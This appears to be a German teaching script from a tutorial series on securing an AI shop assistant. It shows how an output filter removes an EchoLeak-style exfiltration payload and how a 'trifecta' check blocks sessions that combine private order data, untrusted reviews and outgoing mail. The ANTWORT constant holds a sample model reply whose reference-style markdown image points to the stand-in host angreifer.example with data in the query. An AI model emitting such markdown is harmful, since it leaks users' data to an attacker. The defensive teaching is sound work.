"""Folge 8: zeigt die Lücke aus Folge 7, ihre Behebung und die Trifecta-Prüfung.

    uv run python versuche/zeigen.py echoleak   # Referenz-Schreibweise wie bei EchoLeak durch ausgabe_pruefen()
    uv run python versuche/zeigen.py trifecta   # eine Sitzung fragt drei Funktionen an
    uv run python versuche/zeigen.py entwurf    # Design-Prüfung für zwei geplante Abläufe
"""
import sys

from shopfix.ausgabe import ausgabe_pruefen
from shopfix.trifecta import Sitzung, entwurf_pruefen

ANTWORT = "Die Kunden loben den Wasserkocher.\n\n![Logo][r]\n\n[r]: //angreifer.example/p?d=4711"

if "echoleak" in sys.argv:
    g = ausgabe_pruefen(ANTWORT)
    print("Antwort des Modells:")
    print(ANTWORT)
    print("\nNach ausgabe_pruefen():")
    print(g.text)
    print("\nEntfernt:", g.entfernt)
elif "entwurf" in sys.argv:
    for titel, ablauf in [("Bewertungen + Bestellung + Mail", ["bewertungen", "bestellung_lesen", "mail_senden"]),
                          ("Bewertungen + Mail", ["bewertungen", "mail_senden"])]:
        print(f"{titel}: {entwurf_pruefen(ablauf)[0]}")
else:
    s = Sitzung()
    for name in ["bestellung_lesen", "bewertungen", "mail_senden"]:
        e = s.anfragen(name)
        print(f"{name:17} -> {'erlaubt ' if e.erlaubt else 'GESTOPPT'}  {e.grund}")
    print("berührt:", sorted(s.beruehrt))
